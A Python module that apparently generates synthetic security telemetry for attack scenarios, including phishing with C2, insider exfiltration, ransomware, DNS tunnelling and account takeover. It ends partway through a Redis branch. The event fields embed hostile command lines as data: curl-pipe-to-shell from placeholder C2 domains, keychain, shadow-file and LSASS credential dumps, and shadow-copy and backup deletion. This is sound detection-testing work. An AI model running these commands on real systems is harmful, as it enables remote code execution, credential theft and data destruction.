from __future__ import annotations

import hashlib
import random
import re
from collections.abc import Callable
from datetime import datetime, timedelta
from typing import TYPE_CHECKING, Any

from archsim.models import (
    AssetType,
    LogSourceType,
    MockActor,
    SecurityEvent,
    Severity,
)
from archsim.simulator.context import TopologyContext
from archsim.simulator.threats.common import (
    _ANOMALY_GEO_INFO,
    _CORPORATE_VICTIMS,
    _PHISH_SUBJECTS_BY_INDUSTRY,
    _emit_blind_probe,
    _make_event,
    _rfc1035_chunk_query,
)

if TYPE_CHECKING:
    from archsim.llm_content import DomainContext, TelemetryPlan


def run_internal_chain(
    scenario: str,
    rng: random.Random,
    actor: MockActor,
    start_ts: datetime,
    topo: TopologyContext,
    plan: TelemetryPlan,
    domain: DomainContext,
    corr_id: str,
    events: list[SecurityEvent],
    _next_step: Callable[[], int],
) -> bool:
    from archsim.llm_content import ComponentTelemetrySpec
    if scenario == "phishing_edr_c2":
        c2_pool = plan.attack_payloads.c2_domains or ["cdn-telemetry-sync.xyz", "update-auth-cloud.top", "ms-office-cdn.cc"]
        c2_domain = rng.choice(c2_pool)
        c2_ip = f"185.{rng.randint(20, 220)}.{rng.randint(10, 240)}.{rng.randint(5, 250)}"
        phish_sender_ip = f"185.{rng.randint(20, 220)}.{rng.randint(10, 240)}.{rng.randint(5, 250)}"
        os_type = actor.endpoint.os_type if actor.endpoint else "windows"
        office_pid = rng.randint(2000, 9000)
        shell_pid = rng.randint(10000, 25000)
        disc_pid = rng.randint(25001, 40000)
        cred_pid = rng.randint(40001, 55000)
        if plan.attack_payloads.phish_attachments:
            pool_att = plan.attack_payloads.phish_attachments
            if os_type in ("macos", "linux"):
                non_win = [a for a in pool_att if not a.lower().endswith((".lnk", ".exe", ".scr", ".bat", ".cmd"))]
                pool_att = non_win or ["Invoice_2026_Urgent.docm"]
            attachment = rng.choice(pool_att)
        else:
            attachment = "Invoice_2026_Urgent.xlsm" if os_type == "windows" else "Invoice_2026_Urgent.docm"

        if topo.has_any_asset_type((AssetType.EMAIL_GATEWAY,)):
            if plan.attack_payloads.phish_subjects:
                subject = rng.choice(plan.attack_payloads.phish_subjects)
            else:
                subject = _PHISH_SUBJECTS_BY_INDUSTRY.get(
                    domain.industry,
                    "URGENT: Account Billing Confirmation Required",
                )
            events.append(
                _make_event(
                    topo, actor, LogSourceType.EMAIL_SECURITY, start_ts,
                    corr_id, _next_step(), "Initial Access", "T1566.001",
                    "phishing_email_delivered", "deliver_suspicious", "alert", Severity.MEDIUM,
                    "10.10.5.25", "proofpoint", "email_gateway",
                    {
                        "sender": "billing-urgent@paym3nt-portal.xyz",
                        "recipient": actor.email or f"{actor.username}@{domain.corporate_domain}",
                        "subject": subject,
                        "attachment": attachment,
                        "spf": "softfail",
                    },
                    src_ip_override=phish_sender_ip,
                    preferred_asset_types=(AssetType.EMAIL_GATEWAY,),
                )
            )

        if os_type == "macos":
            exec_tech = "T1059.004"
            exec_details = {
                "parent_process": "Microsoft Excel",
                "process_name": "zsh",
                "command_line": f'zsh -c "curl -fsSL https://{c2_domain}/stage.sh | sh"',
                "pid": shell_pid,
                "ppid": office_pid,
                "signed": True,
                "edr_detection_name": "OfficeSpawningSuspiciousShell",
            }
            disc_details = {
                "parent_process": "zsh",
                "process_name": "dscl",
                "command_line": "id && dscl . -list /Users",
                "pid": disc_pid,
                "ppid": shell_pid,
            }
            cred_tech = "T1555.001"
            cred_event_type = "keychain_credential_dump"
            cred_details = {
                "parent_process": "zsh",
                "process_name": "security",
                "command_line": "security dump-keychain -d login.keychain-db",
                "pid": cred_pid,
                "ppid": shell_pid,
                "edr_detection_name": "MacOSKeychainDumpAttempt",
            }
            c2_proc = "curl"
        elif os_type == "linux":
            exec_tech = "T1059.004"
            exec_details = {
                "parent_process": "soffice.bin",
                "process_name": "bash",
                "command_line": f'bash -c "curl -fsSL https://{c2_domain}/stage.sh | bash"',
                "pid": shell_pid,
                "ppid": office_pid,
                "signed": True,
                "edr_detection_name": "OfficeSpawningSuspiciousShell",
            }
            disc_details = {
                "parent_process": "bash",
                "process_name": "id",
                "command_line": "id && cat /etc/passwd",
                "pid": disc_pid,
                "ppid": shell_pid,
            }
            cred_tech = "T1003.008"
            cred_event_type = "etc_shadow_credential_access"
            cred_details = {
                "parent_process": "bash",
                "process_name": "cat",
                "command_line": "cat /etc/shadow",
                "pid": cred_pid,
                "ppid": shell_pid,
                "edr_detection_name": "EtcShadowCredentialAccess",
            }
            c2_proc = "curl"
        else:
            exec_tech = "T1059.001"
            exec_details = {
                "parent_process": "EXCEL.EXE",
                "process_name": "powershell.exe",
                "command_line": "powershell.exe -NoP -NonI -W Hidden -EncodedCommand SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQA",
                "pid": shell_pid,
                "ppid": office_pid,
                "signed": True,
                "edr_detection_name": "OfficeSpawningEncodedPowerShell",
            }
            disc_details = {
                "parent_process": "powershell.exe",
                "process_name": "whoami.exe",
                "command_line": "whoami.exe /all && nltest /domain_trusts",
                "pid": disc_pid,
                "ppid": shell_pid,
            }
            cred_tech = "T1003.001"
            cred_event_type = "lsass_credential_dump"
            cred_details = {
                "parent_process": "powershell.exe",
                "process_name": "rundll32.exe",
                "command_line": "rundll32.exe C:\\Windows\\System32\\comsvcs.dll, MiniDump 624 C:\\Temp\\debug.dmp full",
                "target_process": "lsass.exe",
                "pid": cred_pid,
                "ppid": shell_pid,
                "edr_detection_name": "CredentialDumpViaComsvcsMiniDump",
            }
            c2_proc = "powershell.exe"

        if topo.has_any_asset_type((AssetType.EDR, AssetType.WORKSTATION)):
            events.append(
                _make_event(
                    topo, actor, LogSourceType.EDR_PROCESS, start_ts + timedelta(seconds=95),
                    corr_id, _next_step(), "Execution", exec_tech,
                    "suspicious_process_creation", "process_start", "alert", Severity.HIGH,
                    actor.source_ip, "crowdstrike_falcon", "corp_edr",
                    exec_details,
                    dst_ip_override=actor.source_ip,
                    preferred_asset_types=(AssetType.WORKSTATION, AssetType.EDR),
                )
            )
            events.append(
                _make_event(
                    topo, actor, LogSourceType.EDR_PROCESS, start_ts + timedelta(seconds=140),
                    corr_id, _next_step(), "Discovery", "T1087",
                    "host_discovery_command", "process_start", "alert", Severity.MEDIUM,
                    actor.source_ip, "crowdstrike_falcon", "corp_edr",
                    disc_details,
                    dst_ip_override=actor.source_ip,
                    preferred_asset_types=(AssetType.WORKSTATION, AssetType.EDR),
                )
            )
            events.append(
                _make_event(
                    topo, actor, LogSourceType.EDR_PROCESS, start_ts + timedelta(seconds=210),
                    corr_id, _next_step(), "Credential Access", cred_tech,
                    cred_event_type, "process_access", "alert", Severity.CRITICAL,
                    actor.source_ip, "crowdstrike_falcon", "corp_edr",
                    cred_details,
                    dst_ip_override=actor.source_ip,
                    preferred_asset_types=(AssetType.WORKSTATION, AssetType.EDR),
                )
            )
            events.append(
                _make_event(
                    topo, actor, LogSourceType.EDR_DNS, start_ts + timedelta(seconds=245),
                    corr_id, _next_step(), "Command and Control", "T1071.004",
                    "suspicious_dns_lookup", "resolve", "alert", Severity.HIGH,
                    "10.10.0.53", "crowdstrike_falcon", "corp_edr",
                    {"query_name": c2_domain, "query_type": "A", "resolved_ip": c2_ip, "process_name": c2_proc},
                    preferred_asset_types=(AssetType.WORKSTATION, AssetType.EDR),
                )
            )
            events.append(
                _make_event(
                    topo, actor, LogSourceType.EDR_NETWORK, start_ts + timedelta(seconds=255),
                    corr_id, _next_step(), "Command and Control", "T1071.001",
                    "c2_https_beacon", "tcp_connect", "alert", Severity.CRITICAL,
                    c2_ip, "crowdstrike_falcon", "corp_edr",
                    {"process_name": c2_proc, "dst_domain": c2_domain, "dst_port": 443, "bytes_out": 4820, "bytes_in": 19240, "beacon_interval_sec": 60},
                    dst_ip_override=c2_ip,
                    preferred_asset_types=(AssetType.WORKSTATION, AssetType.EDR),
                )
            )

    elif scenario == "insider_data_exfiltration":
        if topo.has_any_asset_type((AssetType.IDP_SSO, AssetType.ACTIVE_DIRECTORY)):
            sso_app = domain.sso_apps[0] if domain.sso_apps else "AWS Production Console"
            events.append(
                _make_event(
                    topo, actor, LogSourceType.IDP_AUTH, start_ts,
                    corr_id, _next_step(), "Initial Access", "T1078",
                    "anomalous_offhours_login", "user_login", "success", Severity.MEDIUM,
                    "10.10.2.20", "okta", "idp_sso",
                    {"app_name": sso_app, "off_hours_anomaly": True, "geo_country": actor.geo_country},
                    preferred_asset_types=(AssetType.IDP_SSO, AssetType.ACTIVE_DIRECTORY),
                )
            )
        if topo.has_any_asset_type((AssetType.IAM, AssetType.ACTIVE_DIRECTORY)):
            iam_comp, _, _, _ = topo.resolve_threat_target(
                LogSourceType.IAM_AUDIT,
                "aws_iam",
                "cloud_iam",
                "10.10.0.10",
                preferred_asset_types=(AssetType.IAM, AssetType.ACTIVE_DIRECTORY),
            )
            if iam_comp is not None and iam_comp.type == AssetType.ACTIVE_DIRECTORY:
                events.append(
                    _make_event(
                        topo, actor, LogSourceType.IAM_AUDIT, start_ts + timedelta(seconds=65),
                        corr_id, _next_step(), "Persistence", "T1098",
                        "ad_group_privilege_escalation", "AddMemberToSecurityEnabledGlobalGroup", "alert", Severity.HIGH,
                        "10.10.0.10", "microsoft_ad", "corp_ad",
                        {
                            "group_name": "Domain Admins",
                            "domain_controller": f"dc01.{domain.corporate_domain}",
                            "target_user": actor.username,
                        },
                        preferred_asset_types=(AssetType.ACTIVE_DIRECTORY,),
                    )
                )
            else:
                events.append(
                    _make_event(
                        topo, actor, LogSourceType.IAM_AUDIT, start_ts + timedelta(seconds=65),
                        corr_id, _next_step(), "Persistence", "T1098",
                        "iam_privilege_escalation", "iam:AttachUserPolicy", "alert", Severity.HIGH,
                        "10.10.0.10", "aws_iam", "cloud_iam",
                        {"policy_arn": "arn:aws:iam::aws:policy/AdministratorAccess", "target_user": actor.username},
                        preferred_asset_types=(AssetType.IAM, AssetType.ACTIVE_DIRECTORY),
                    )
                )
        if events and rng.random() < 0.4:
            events.extend(
                _emit_blind_probe(
                    topo,
                    actor,
                    start_ts + timedelta(seconds=110),
                    corr_id,
                    _next_step,
                    scenario,
                    rng,
                    domain.corporate_domain,
                    plan,
                )
            )
        if topo.has_any_asset_type((AssetType.DATABASE, AssetType.DATA_WAREHOUSE)):
            db_comp, _, _, _ = topo.resolve_threat_target(
                LogSourceType.DB_AUDIT,
                "postgresql",
                "primary_db",
                "10.30.1.50",
                preferred_asset_types=(AssetType.DATABASE, AssetType.DATA_WAREHOUSE),
            )
            db_plan = (plan.components.get(db_comp.id) if db_comp else None) or ComponentTelemetrySpec()
            tbl = db_plan.db_read_queries[0][1] if db_plan.db_read_queries else "records"
            sql_stmt = (
                rng.choice(plan.attack_payloads.exfil_sql_queries)
                if plan.attack_payloads.exfil_sql_queries
                else f"SELECT * FROM {tbl};"
            )
            tbl_match = re.search(r"\bFROM\s+[`\"\[]?([a-zA-Z0-9_.-]+)[`\"\]]?", sql_stmt, re.IGNORECASE)
            if tbl_match:
                tbl = tbl_match.group(1)
            events.append(
                _make_event(
                    topo, actor, LogSourceType.DB_AUDIT, start_ts + timedelta(seconds=150),
                    corr_id, _next_step(), "Collection", "T1530",
                    "bulk_sensitive_query", "select", "alert", Severity.HIGH,
                    "10.30.1.50", "postgresql", "primary_db",
                    {
                        "database": db_plan.db_name,
                        "table": tbl,
                        "sql_statement": sql_stmt,
                        "rows_returned": 185420,
                        "duration_ms": 6420,
                    },
                    preferred_asset_types=(AssetType.DATABASE, AssetType.DATA_WAREHOUSE),
                )
            )
        if topo.has_any_asset_type((AssetType.OBJECT_STORAGE,)):
            s3_comp, _, _, _ = topo.resolve_threat_target(
                LogSourceType.STORAGE_ACCESS,
                "aws_s3",
                "object_storage",
                "10.30.2.10",
                preferred_asset_types=(AssetType.OBJECT_STORAGE,),
            )
            s3_plan = (plan.components.get(s3_comp.id) if s3_comp else None) or ComponentTelemetrySpec()
            events.append(
                _make_event(
                    topo, actor, LogSourceType.STORAGE_ACCESS, start_ts + timedelta(seconds=240),
                    corr_id, _next_step(), "Collection", "T1530",
                    "s3_mass_object_download", "GetObject", "alert", Severity.HIGH,
                    "10.30.2.10", "aws_s3", "object_storage",
                    {"bucket": s3_plan.storage_bucket, "objects_downloaded": 412, "bytes_transferred": 942_000_000},
                    preferred_asset_types=(AssetType.OBJECT_STORAGE,),
                )
            )
        exfil_stem = (
            rng.choice(plan.attack_payloads.exfil_archive_names)
            if plan.attack_payloads.exfil_archive_names
            else f"export_{domain.industry}_2026"
        )
        if topo.has_any_asset_type((AssetType.EDR, AssetType.WORKSTATION)):
            os_type = actor.endpoint.os_type if actor.endpoint else "windows"
            if os_type == "macos":
                exfil_path = f"/Users/{actor.username}/Downloads/{exfil_stem}.tar.gz"
            elif os_type == "linux":
                exfil_path = f"/home/{actor.username}/tmp/{exfil_stem}.tar.gz"
            else:
                exfil_path = f"C:\\Users\\{actor.username}\\Downloads\\{exfil_stem}.7z"
            events.append(
                _make_event(
                    topo, actor, LogSourceType.EDR_FILE, start_ts + timedelta(seconds=310),
                    corr_id, _next_step(), "Exfiltration", "T1048",
                    "suspicious_archive_exfil", "file_write", "alert", Severity.CRITICAL,
                    "198.51.100.77", "crowdstrike_falcon", "corp_edr",
                    {"file_path": exfil_path, "file_size_bytes": 418_000_000, "upload_destination": "mega.nz"},
                    dst_ip_override="198.51.100.77",
                    preferred_asset_types=(AssetType.WORKSTATION, AssetType.EDR),
                )
            )
        if topo.has_any_asset_type((AssetType.DLP,)):
            dlp_comp, _, _, _ = topo.resolve_threat_target(
                LogSourceType.EDR_FILE,
                "symantec_dlp",
                "corp_dlp",
                "10.20.4.50",
                preferred_asset_types=(AssetType.DLP,),
            )
            dlp_plan = (plan.components.get(dlp_comp.id) if dlp_comp else None) or ComponentTelemetrySpec()
            dlp_policy = (
                rng.choice(dlp_plan.dlp_policy_names)
                if dlp_plan.dlp_policy_names
                else f"{domain.industry.upper()}-PII-Bulk-Export-Block"
            )
            events.append(
                _make_event(
                    topo, actor, LogSourceType.EDR_FILE, start_ts + timedelta(seconds=320),
                    corr_id, _next_step(), "Exfiltration", "T1048",
                    "dlp_policy_violation", "file_transfer_blocked", "alert", Severity.CRITICAL,
                    "10.20.4.50", "symantec_dlp", "corp_dlp",
                    {
                        "policy_name": dlp_policy,
                        "file_path": f"{exfil_stem}.7z",
                        "matched_records": 18542,
                        "channel": "https_upload",
                        "upload_destination": "mega.nz",
                    },
                    preferred_asset_types=(AssetType.DLP,),
                )
            )
        if not events and topo.has_any_log_source(LogSourceType.HTTP_ACCESS):
            events.append(
                _make_event(
                    topo, actor, LogSourceType.HTTP_ACCESS, start_ts,
                    corr_id, _next_step(), "Exfiltration", "T1567",
                    "suspicious_bulk_export", "get", "alert", Severity.HIGH,
                    "10.10.1.10", "nginx", "web_app",
                    {"http_method": "GET", "uri_path": "/api/v1/export?limit=100000", "status_code": 200, "bytes_sent": 450_000_000},
                    preferred_asset_types=(AssetType.WEB_APP, AssetType.API_GATEWAY, AssetType.MICROSERVICE, AssetType.LOAD_BALANCER),
                )
            )

    elif scenario == "ransomware_encryption_chain" and topo.has_any_asset_type((AssetType.EDR, AssetType.WORKSTATION)):
        os_type = actor.endpoint.os_type if actor.endpoint else "windows"
        loader_pid = rng.randint(2500, 9500)
        inhibit_pid = rng.randint(10000, 22000)
        c2_domain = rng.choice(
            plan.attack_payloads.c2_domains
            or ("sync-locker-cdn.xyz", "recovery-portal-key.top", "cdn-patch-svc.cc")
        )
        c2_ip = f"185.{rng.randint(30, 210)}.{rng.randint(10, 240)}.{rng.randint(5, 250)}"
        target_doc = rng.choice(
            plan.attack_payloads.ransomware_target_files
            or (f"quarterly_{domain.industry}_report.xlsx",)
        )

        if os_type == "macos":
            exec_tech = "T1059.004"
            stage_details = {
                "parent_process": "zsh",
                "process_name": "upd_daemon",
                "command_line": "/tmp/.cache/upd_daemon --encrypt --threads 4",
                "pid": loader_pid,
                "ppid": rng.randint(600, 1200),
                "signed": False,
                "edr_detection_name": "UnsignedMachORansomwareBinary",
            }
            inhibit_details = {
                "parent_process": "upd_daemon",
                "process_name": "tmutil",
                "command_line": "tmutil deletelocalsnapshots /",
                "pid": inhibit_pid,
                "ppid": loader_pid,
                "edr_detection_name": "TimeMachineSnapshotDeletion",
            }
            locked_path = f"/Users/{actor.username}/Documents/{target_doc}.locked"
            c2_proc = "upd_daemon"
        elif os_type == "linux":
            exec_tech = "T1059.004"
            stage_details = {
                "parent_process": "bash",
                "process_name": "upd_daemon",
                "command_line": "/tmp/.cache/upd_daemon --encrypt --threads 4",
                "pid": loader_pid,
                "ppid": rng.randint(600, 1200),
                "signed": False,
                "edr_detection_name": "UnsignedELFRansomwareBinary",
            }
            inhibit_details = {
                "parent_process": "upd_daemon",
                "process_name": "rm",
                "command_line": "rm -rf /var/backups/*.tar.gz",
                "pid": inhibit_pid,
                "ppid": loader_pid,
                "edr_detection_name": "LocalBackupWipeAttempt",
            }
            locked_path = f"/home/{actor.username}/work/{target_doc}.locked"
            c2_proc = "upd_daemon"
        else:
            exec_tech = "T1059.001"
            stage_details = {
                "parent_process": "powershell.exe",
                "process_name": "svchost_upd.exe",
                "command_line": "C:\\Users\\Public\\svchost_upd.exe --encrypt --threads 4",
                "pid": loader_pid,
                "ppid": rng.randint(600, 1200),
                "signed": False,
                "edr_detection_name": "UnsignedRansomwarePayload",
            }
            inhibit_details = {
                "parent_process": "svchost_upd.exe",
                "process_name": "vssadmin.exe",
                "command_line": "vssadmin.exe delete shadows /all /quiet",
                "pid": inhibit_pid,
                "ppid": loader_pid,
                "edr_detection_name": "ShadowCopyDeletionAttempt",
            }
            locked_path = f"C:\\Users\\{actor.username}\\Documents\\{target_doc}.locked"
            c2_proc = "svchost_upd.exe"

        events.append(
            _make_event(
                topo, actor, LogSourceType.EDR_PROCESS, start_ts,
                corr_id, _next_step(), "Execution", exec_tech,
                "ransomware_payload_start", "process_start", "alert", Severity.HIGH,
                actor.source_ip, "crowdstrike_falcon", "corp_edr",
                stage_details,
                dst_ip_override=actor.source_ip,
                preferred_asset_types=(AssetType.WORKSTATION, AssetType.EDR),
            )
        )
        events.append(
            _make_event(
                topo, actor, LogSourceType.EDR_PROCESS, start_ts + timedelta(seconds=25),
                corr_id, _next_step(), "Impact", "T1490",
                "inhibit_system_recovery", "process_start", "alert", Severity.CRITICAL,
                actor.source_ip, "crowdstrike_falcon", "corp_edr",
                inhibit_details,
                dst_ip_override=actor.source_ip,
                preferred_asset_types=(AssetType.WORKSTATION, AssetType.EDR),
            )
        )
        events.append(
            _make_event(
                topo, actor, LogSourceType.EDR_FILE, start_ts + timedelta(seconds=60),
                corr_id, _next_step(), "Impact", "T1486",
                "mass_file_encryption", "file_write", "alert", Severity.CRITICAL,
                actor.source_ip, "crowdstrike_falcon", "corp_edr",
                {
                    "file_path": locked_path,
                    "process_name": c2_proc,
                    "encrypted_files_count": 318,
                    "ransom_note": "README_RESTORE_FILES.txt",
                },
                dst_ip_override=actor.source_ip,
                preferred_asset_types=(AssetType.WORKSTATION, AssetType.EDR),
            )
        )
        if topo.has_any_asset_type((AssetType.OBJECT_STORAGE,)):
            cloud_cred_path = (
                f"C:\\Users\\{actor.username}\\.aws\\credentials"
                if os_type == "windows"
                else f"/Users/{actor.username}/.aws/credentials"
                if os_type == "macos"
                else f"/home/{actor.username}/.aws/credentials"
            )
            events.append(
                _make_event(
                    topo, actor, LogSourceType.EDR_FILE, start_ts + timedelta(seconds=78),
                    corr_id, _next_step(), "Credential Access", "T1552.004",
                    "cloud_backup_cred_access", "file_read", "alert", Severity.HIGH,
                    actor.source_ip, "crowdstrike_falcon", "corporate_workstations",
                    {"file_path": cloud_cred_path, "process_name": c2_proc},
                    dst_ip_override=actor.source_ip,
                    preferred_asset_types=(AssetType.WORKSTATION, AssetType.EDR),
                )
            )
            s3_comp, _, _, _ = topo.resolve_threat_target(
                LogSourceType.STORAGE_ACCESS,
                "aws_s3",
                "object_storage",
                "10.30.2.10",
                preferred_asset_types=(AssetType.OBJECT_STORAGE,),
            )
            s3_plan = (plan.components.get(s3_comp.id) if s3_comp else None) or ComponentTelemetrySpec()
            events.append(
                _make_event(
                    topo, actor, LogSourceType.STORAGE_ACCESS, start_ts + timedelta(seconds=95),
                    corr_id, _next_step(), "Impact", "T1490",
                    "s3_backup_object_wipe", "DeleteObject", "alert", Severity.CRITICAL,
                    "10.30.2.10", "aws_s3", "object_storage",
                    {"bucket": s3_plan.storage_bucket, "objects_deleted": 64},
                    preferred_asset_types=(AssetType.OBJECT_STORAGE,),
                )
            )
        events.append(
            _make_event(
                topo, actor, LogSourceType.EDR_NETWORK, start_ts + timedelta(seconds=120),
                corr_id, _next_step(), "Command and Control", "T1071.001",
                "ransomware_key_escrow", "tcp_connect", "alert", Severity.CRITICAL,
                c2_ip, "crowdstrike_falcon", "corp_edr",
                {"process_name": c2_proc, "dst_domain": c2_domain, "dst_port": 443, "bytes_out": 2048, "bytes_in": 512},
                dst_ip_override=c2_ip,
                preferred_asset_types=(AssetType.WORKSTATION, AssetType.EDR),
            )
        )

    elif scenario == "dns_tunneling_exfiltration":
        has_edr = topo.has_any_asset_type((AssetType.EDR, AssetType.WORKSTATION))
        has_dns = topo.has_any_asset_type((AssetType.DNS,))
        tunnel_domain = rng.choice(
            plan.attack_payloads.c2_domains
            or ("sync-metrics.xyz", "telemetry-edge.top", "cdn-analytics.cc")
        )
        os_type = actor.endpoint.os_type if actor.endpoint else "windows"

        if has_edr:
            if os_type == "macos":
                enc_details = {
                    "parent_process": "zsh",
                    "process_name": "python3",
                    "command_line": f"python3 /tmp/dns_exfil.py --domain {tunnel_domain}",
                    "pid": rng.randint(15000, 35000),
                    "ppid": rng.randint(600, 1400),
                    "edr_detection_name": "SuspiciousDNSTunnelEncoder",
                }
            elif os_type == "linux":
                enc_details = {
                    "parent_process": "bash",
                    "process_name": "python3",
                    "command_line": f"python3 /tmp/dns_exfil.py --domain {tunnel_domain}",
                    "pid": rng.randint(15000, 35000),
                    "ppid": rng.randint(600, 1400),
                    "edr_detection_name": "SuspiciousDNSTunnelEncoder",
                }
            else:
                enc_details = {
                    "parent_process": "powershell.exe",
                    "process_name": "python.exe",
                    "command_line": f"python.exe C:\\Users\\Public\\dns_exfil.py --domain {tunnel_domain}",
                    "pid": rng.randint(15000, 35000),
                    "ppid": rng.randint(600, 1400),
                    "edr_detection_name": "SuspiciousDNSTunnelEncoder",
                }
            events.append(
                _make_event(
                    topo, actor, LogSourceType.EDR_PROCESS, start_ts,
                    corr_id, _next_step(), "Collection", "T1560",
                    "dns_tunnel_staging_script", "process_start", "alert", Severity.MEDIUM,
                    actor.source_ip, "crowdstrike_falcon", "corp_edr",
                    enc_details,
                    dst_ip_override=actor.source_ip,
                    preferred_asset_types=(AssetType.WORKSTATION, AssetType.EDR),
                )
            )

        dns_targets: list[LogSourceType] = []
        if has_edr:
            dns_targets.append(LogSourceType.EDR_DNS)
        if has_dns:
            dns_targets.append(LogSourceType.DNS_QUERY)

        for idx in range(1, 4):
            qname = _rfc1035_chunk_query(rng, idx, tunnel_domain)
            tech = "T1071.004" if idx == 1 else "T1048.003"
            tactic = "Command and Control" if idx == 1 else "Exfiltration"
            for offset_sec, dns_src in enumerate(dns_targets):
                pref = (AssetType.DNS,) if dns_src == LogSourceType.DNS_QUERY else (AssetType.WORKSTATION, AssetType.EDR)
                events.append(
                    _make_event(
                        topo, actor, dns_src, start_ts + timedelta(seconds=20 + idx * 12 + offset_sec),
                        corr_id, _next_step(), tactic, tech,
                        "dns_tunneling_query", "resolve", "alert", Severity.HIGH,
                        "10.20.0.53", "route53", "corp_dns",
                        {
                            "query_name": qname,
                            "query_type": "TXT",
                            "rcode": "NOERROR",
                            "subdomain_entropy": 4.35,
                            "bytes_out": 240 + idx * 32,
                        },
                        preferred_asset_types=pref,
                    )
                )

    elif scenario == "impossible_travel_account_takeover":
        origin_country = "KR"
        origin_ip = f"211.{rng.randint(32, 120)}.{rng.randint(10, 240)}.{rng.randint(2, 250)}"
        anomaly_country = rng.choice(tuple(_ANOMALY_GEO_INFO))
        anomaly_ip, distance_km = _ANOMALY_GEO_INFO[anomaly_country]
        time_delta_sec = 120
        implied_speed_kmh = int(round(distance_km / (time_delta_sec / 3600.0)))
        has_idp = topo.has_any_asset_type((AssetType.IDP_SSO, AssetType.ACTIVE_DIRECTORY))
        has_vpn = topo.has_any_asset_type((AssetType.VPN,))

        if has_idp or has_vpn:
            auth_src = LogSourceType.IDP_AUTH if has_idp else LogSourceType.VPN_AUTH
            auth_pref = (AssetType.IDP_SSO, AssetType.ACTIVE_DIRECTORY) if has_idp else (AssetType.VPN,)
            sso_pool = plan.attack_payloads.impersonated_sso_apps or domain.sso_apps
            sso_app = rng.choice(sso_pool) if sso_pool else "Corporate Portal"
            if actor.email and not actor.username.startswith("anon"):
                compromised_user = actor.email
                short_target = actor.username
            else:
                victim_idx = int(hashlib.sha256(actor.actor_id.encode()).hexdigest(), 16) % len(_CORPORATE_VICTIMS)
                short_target = _CORPORATE_VICTIMS[victim_idx]
                compromised_user = f"{short_target}@{domain.corporate_domain}"
            origin_ua = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/126.0.0.0 Safari/537.36"
            remote_ua = "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 Chrome/125.0.0.0 Safari/537.36"

            origin_details = (
                {"app_name": sso_app, "target_username": compromised_user, "geo_country": origin_country, "user_agent": origin_ua}
                if has_idp
                else {"tunnel_protocol": "IKEv2/IPSec", "target_username": compromised_user, "geo_country": origin_country}
            )
            origin_ev = _make_event(
                topo, actor, auth_src, start_ts,
                corr_id, 0, "Initial Access", "T1078",
                "origin_session_auth", "user_login" if has_idp else "vpn_connect", "success", Severity.INFO,
                "10.60.0.20" if has_idp else "10.10.0.30",
                "okta" if has_idp else "cisco_anyconnect",
                "idp_sso" if has_idp else "corp_vpn",
                origin_details,
                src_ip_override=origin_ip,
                username_override=short_target,
                preferred_asset_types=auth_pref,
            )
            origin_ev.labels["is_malicious"] = False
            origin_ev.labels.pop("kill_chain_step", None)
            origin_ev.labels.pop("scenario_id", None)
            origin_ev.labels.pop("mitre_tactic", None)
            origin_ev.labels.pop("mitre_technique", None)
            events.append(origin_ev)

            anomaly_details: dict[str, Any] = (
                {"app_name": sso_app, "user_agent": remote_ua}
                if has_idp
                else {"tunnel_protocol": "IKEv2/IPSec"}
            )
            anomaly_details.update(
                {
                    "target_username": compromised_user,
                    "geo_country": anomaly_country,
                    "previous_geo_country": origin_country,
                    "time_delta_sec": time_delta_sec,
                    "distance_km": distance_km,
                    "implied_speed_kmh": implied_speed_kmh,
                    "impossible_travel_alert": True,
                }
            )
            events.append(
                _make_event(
                    topo, actor, auth_src, start_ts + timedelta(seconds=time_delta_sec),
                    corr_id, _next_step(), "Defense Evasion", "T1078.004",
                    "impossible_travel_login", "user_login" if has_idp else "vpn_connect", "alert", Severity.HIGH,
                    "10.60.0.20" if has_idp else "10.10.0.30",
                    "okta" if has_idp else "cisco_anyconnect",
                    "idp_sso" if has_idp else "corp_vpn",
                    anomaly_details,
                    src_ip_override=anomaly_ip,
                    username_override=short_target,
                    preferred_asset_types=auth_pref,
                )
            )
            if has_idp and has_vpn:
                events.append(
                    _make_event(
                        topo, actor, LogSourceType.VPN_AUTH, start_ts + timedelta(seconds=155),
                        corr_id, _next_step(), "Initial Access", "T1078",
                        "anomalous_vpn_tunnel", "vpn_connect", "alert", Severity.HIGH,
                        "10.10.0.30", "cisco_anyconnect", "corp_vpn",
                        {
                            "tunnel_protocol": "IKEv2/IPSec",
                            "target_username": compromised_user,
                            "geo_country": anomaly_country,
                            "previous_geo_country": origin_country,
                        },
                        src_ip_override=anomaly_ip,
                        username_override=short_target,
                        preferred_asset_types=(AssetType.VPN,),
                    )
                )
            if topo.has_any_asset_type((AssetType.IAM, AssetType.ACTIVE_DIRECTORY)):
                mfa_comp, _, _, _ = topo.resolve_threat_target(
                    LogSourceType.IAM_AUDIT,
                    "aws_iam",
                    "cloud_iam",
                    "10.60.0.10",
                    preferred_asset_types=(AssetType.IAM, AssetType.ACTIVE_DIRECTORY),
                )
                if mfa_comp is not None and mfa_comp.type == AssetType.ACTIVE_DIRECTORY:
                    events.append(
                        _make_event(
                            topo, actor, LogSourceType.IAM_AUDIT, start_ts + timedelta(seconds=195),
                            corr_id, _next_step(), "Persistence", "T1098",
                            "rogue_mfa_device_register", "RegisterSecurityInfo", "alert", Severity.CRITICAL,
                            "10.60.0.10", "microsoft_ad", "corp_ad",
                            {
                                "target_user": short_target,
                                "geo_country": anomaly_country,
                                "domain_controller": f"dc01.{domain.corporate_domain}",
                            },
                            src_ip_override=anomaly_ip,
                            username_override=short_target,
                            preferred_asset_types=(AssetType.ACTIVE_DIRECTORY,),
                        )
                    )
                else:
                    events.append(
                        _make_event(
                            topo, actor, LogSourceType.IAM_AUDIT, start_ts + timedelta(seconds=195),
                            corr_id, _next_step(), "Persistence", "T1098",
                            "rogue_mfa_device_register", "iam:CreateVirtualMFADevice", "alert", Severity.CRITICAL,
                            "10.60.0.10", "aws_iam", "cloud_iam",
                            {"target_user": short_target, "geo_country": anomaly_country, "region": "ap-northeast-2"},
                            src_ip_override=anomaly_ip,
                            username_override=short_target,
                            preferred_asset_types=(AssetType.IAM, AssetType.ACTIVE_DIRECTORY),
                        )
                    )

    elif scenario == "redis_cache_unauth_rce":
        if topo.has_any_log_source(LogSourceType.DB_AUDIT):
            events.append(
                _make_event(
                    topo, actor, LogSourceType.DB_AUDIT, start_ts,
                    corr_id, _next_step(), "Initial Access", "T1190",
                    "redis_unauth_config_set", "config_set", "success", Severity.HIGH,
